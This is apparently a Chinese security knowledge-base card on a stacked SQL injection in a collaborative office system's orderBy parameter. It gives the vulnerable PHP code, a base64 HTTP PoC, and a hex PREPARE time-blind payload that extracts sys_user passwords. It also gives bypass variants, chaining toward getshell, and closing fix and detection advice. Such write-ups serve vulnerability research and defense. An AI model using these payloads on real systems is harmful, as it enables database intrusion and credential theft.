---
id: web-generic-sqli-collab-office-printtradeblock-orderby-limit-stacked-hex-blind
title: 某协同办公系统 block-printTradeBlock 的 orderBy 参数堆叠 SQL 注入：limit 段截断后不做校验直接拼接，下划线被过滤时用 0x 预处理语句完成时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: orderby-limit-truncated-stacked-hex-prepared-time-blind
tags:
- php
- sqli
- order-by
- limit
- stacked-query
- mysql
- prepared-statement
- hex
- time-blind
- base64
- filter-bypass
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1474
  verified_at: '2026-12-21T14:45:52+08:00'
  notes: 已对照原文与6图核对：dao.class.php orderBy 先 str_replace 过滤 |/SOH/_，stripos(limit) 截断后 limit 段未过滤直接拼接、驱动支持多语句；limit 0,1;select sleep 载荷及 base64 一致；过滤下划线后用 0x 预处理语句时间盲注、脚本输出 admin 一致；原文以测试环境版本 4.6.1 为例，未给受影响区间，affected_versions 未设；dedup top1 为同源 orderBy limit 缺陷另一产品的 INTO OUTFILE 路线卡，入口与利用形态不同，并列保留。未验证点：PoC 未执行。
url: /docs/web/generic/sqli/web-generic-sqli-collab-office-printtradeblock-orderby-limit-stacked-hex-blind/
draft: false
kb_aliases:
- 某协同办公系统 orderBy SQL 注入
- block-printTradeBlock orderBy 注入
- orderBy limit 段未过滤 堆叠注入
- 下划线过滤 预处理语句 绕过
- 0x 十六进制 PREPARE 多语句盲注
- param base64 JSON orderBy
---

## 一句话结论

某协同办公系统的 DAO 把 `param`（base64 JSON）里 `orderBy` 参数的 `limit` 之后部分（`$limit`）原样拼进 SQL：先用 `str_replace` 过滤 `|`、SOH、`_`，再以 `stripos($order, 'limit')` 切成前段 `$orders` 与后段 `$limit`，只校验前段、后段不做任何过滤；由于数据库驱动支持多语句，在 `orderBy` 中写 `id limit 0,1;select ...#` 即可堆叠执行任意 SQL。表名/列名里的 `_` 会被过滤掉，把整条注入语句转成 `0x` 十六进制后交给 MySQL 的 `set @query=0x...;prepare stmt from @query;execute stmt;` 即可绕过并做时间盲注（原文脚本据此逐字符猜出 `sys_user.password`）。

## 原理

- **入口与参数**：页面 `cash/block-printTradeBlock.html` 会调用 `orderBy()`；请求参数 `param` 是 base64 编码的 JSON，其中 `orderBy` 字段即注入点，例如 `{"orderBy":"id limit 0,1;..."}`。
- **漏洞代码**（`/lib/base/dao/dao.class.php` 的 `orderBy()`，原文节选）：

  ```php
  public function orderBy($order)
  {
      if($this->inCondition and !$this->conditionIsTrue) return $this;
      $order = str_replace(array('|', "\x01", '_'), ' ', $order);  // 过滤 |、SOH、_
      $pos    = stripos($order, 'limit');
      $orders = $pos ? substr($order, 0, $pos) : $order;
      $limit  = $pos ? substr($order, $pos) : '';                  // 截 limit
      $orders = trim($orders);
      ...
      $order = join(',', $orders) . ' ' . $limit;                  // 直接拼接
      $this->sql .= ' ' . DAO::ORDERBY . " $order";
      return $this;
  }
  ```

  原文中 `str_replace` 数组的第二项是不可见的 SOH 字符（正文说明为过滤 `|`、SOH、`_`）。
- **为什么成立**：`stripos` 一旦找到 `limit`，其后内容全部归入 `$limit`；原文展示的校验只覆盖 `limit` 之前的 `$orders`，`$limit` 不做任何过滤就拼回 SQL。因此 `id limit 0,1;select if(...,sleep(2),1)#` 中 `limit 0,1` 合法结束原查询，分号后的 `select` 作为第二条语句执行，末尾 `#` 注释掉应用追加的剩余 SQL。
- **多语句**：该协同系统框架的数据库驱动支持一次执行多条语句（原文明确"支持多语句查询"），所以可堆叠 `select`/`update` 等语句，而不只是联合/报错注入。
- **下划线过滤的绕过**：`_` 被 `str_replace` 换成空格，直接写 `sys_user` 会变成 `sys user` 语法错误。把整条子查询转成十六进制字面量（`0x7365...`），配合 MySQL 用户变量预处理：

  ```sql
  set @query=0x<hex>;prepare stmt from @query;execute stmt;
  ```

  十六进制数字串不含 `_`，`PREPARE` 执行时才还原成含 `sys_user`、`substr` 等带下划线标识符的完整 SQL；整段放在 `limit 0,1;` 之后即可通过过滤。
- **时间盲注**：用 `select if(30<ord(substr(password,1,1)),sleep(2),1) from sys_user` 按响应是否延时约 2 秒判断真假，逐字符猜 `password` 列（原文脚本显示先猜长度 5，再爆破出 `admin`）。

## 触发条件

- 目标使用该协同办公系统（原文以测试时的最新版 4.6.1 为例），存在调用 `orderBy()` 的页面，且 `param`（base64 JSON）中的 `orderBy` 可控（原文未写明该页面是否需要登录）。
- 数据库驱动允许堆叠多语句；数据库账号能查询 `sys_user` 等表。
- `limit` 关键字必须出现在 `orderBy` 输入中才会触发截断，注入内容须放在 `limit` 之后。

## 利用步骤

1. 确认页面可访问、`param` 会被 base64 解码为 JSON 并取 `orderBy`。
2. 最短载荷验证堆叠与延时：`orderBy` 填 `id limit 0,1;select if(1=2,1,sleep(2))#`，响应延时约 2 秒说明 `limit` 段注入成立（原文截图请求即此 payload）。
3. 因 `_` 被过滤，把目标 SQL 整句 hex 化，套 `set @query=0x...;prepare stmt from @query;execute stmt;` 作为 `limit 0,1;` 之后的第二条语句。
4. 用脚本按响应时间逐字符判断：先猜长度，再猜 `ord(substr(password,i,1))`。
5. 得到 `sys_user` 中的口令后可登录后台，衔接后台附件删除 / 安装向导等后续利用（见关联卡）。

## PoC

步骤 2 的 JSON 与 base64（`param` 值）：

```json
{"orderBy":"id limit 0,1;select if(1=2,1,sleep(2))#"}
```

```text
eyJvcmRlckJ5IjoiaWQgbGltaXQgMCwxO3NlbGVjdCBpZigxPTIsMSxzbGVlcCgyKSkjIiB9
```

```http
GET /<app>/www/cash/block-printTradeBlock.html?param=eyJvcmRlckJ5IjoiaWQgbGltaXQgMCwxO3NlbGVjdCBpZigxPTIsMSxzbGVlcCgyKSkjIiB9 HTTP/1.1
Host: <target>
```

步骤 3 的预编译 hex 盲注（`param` 解码后的 JSON）：

```json
{"orderBy":"id limit 0,1;set @query=0x73656c6563742069662833303c6f7264287375627374722870617373776f72642c312c3129292c736c6565702832292c31292066726f6d207379735f75736572;prepare stmt from @query;execute stmt;"}
```

其中 hex 解码为：

```sql
select if(30<ord(substr(password,1,1)),sleep(2),1) from sys_user
```

## 变体与关联

- 同一 `orderBy()` 的 `limit` 段缺陷在同源代码的另一协同产品线也被利用，见 [[web-generic-sqli-zentao-block-orderby-limit-into-outfile-webshell]]（该场景走 `INTO OUTFILE` 写 webshell，目标不同）。
- 预处理语句 + hex 的通用绕过手法：[[web-generic-sqli-mysql-stacked-prepare-execute-hex-char-keyword-bypass]]。
- 由本注入延伸的后续利用：[[web-generic-file-inclusion-collab-office-sqli-sysfile-pathname-unlink-arbitrary-delete]]（改 `sys_file` 实现任意文件删除）与 [[web-php-rce-collab-office-install-prefix-config-injection-getshell]]（删配置触发重装 Getshell）。
- 变体：`#` 换成 `-- `（带空格），`sleep(2)` 换成 `benchmark()` 或 `if(...,extractvalue(...))` 报错盲注；`stripos` 不区分大小写，`LIMIT` 一样能触发截断。
- 边界：`_` 会被替换成空格，hex 内没有 `_` 不受影响；若数据库连接禁用多语句或 `set`/`prepare` 被过滤，该路径失效。

## 检测与防御

- 修复：`orderBy()` 不能只校验 `limit` 前段；`limit` 必须解析为数字或 `offset,count` 后重新拼接，`ORDER BY` 字段用白名单映射；`str_replace` 黑名单不等于过滤。
- 加固：连接层禁用多语句（PDO `MYSQL_ATTR_MULTI_STATEMENTS=false`、避免 `mysqli_multi_query`）；数据库账号最小权限；关闭详细报错。
- 检测：`param` base64 解码后 `orderBy` 出现 `limit`、`;`、`sleep(`、`prepare`、`set @`、长 `0x` 十六进制；数据库日志出现 `PREPARE`/`EXECUTE` 或 `SLEEP`；同一接口短时间多次请求且响应接近固定延时。
- 业务侧：`param` 用 base64+JSON 传输不代表可信，服务端必须校验每个字段。
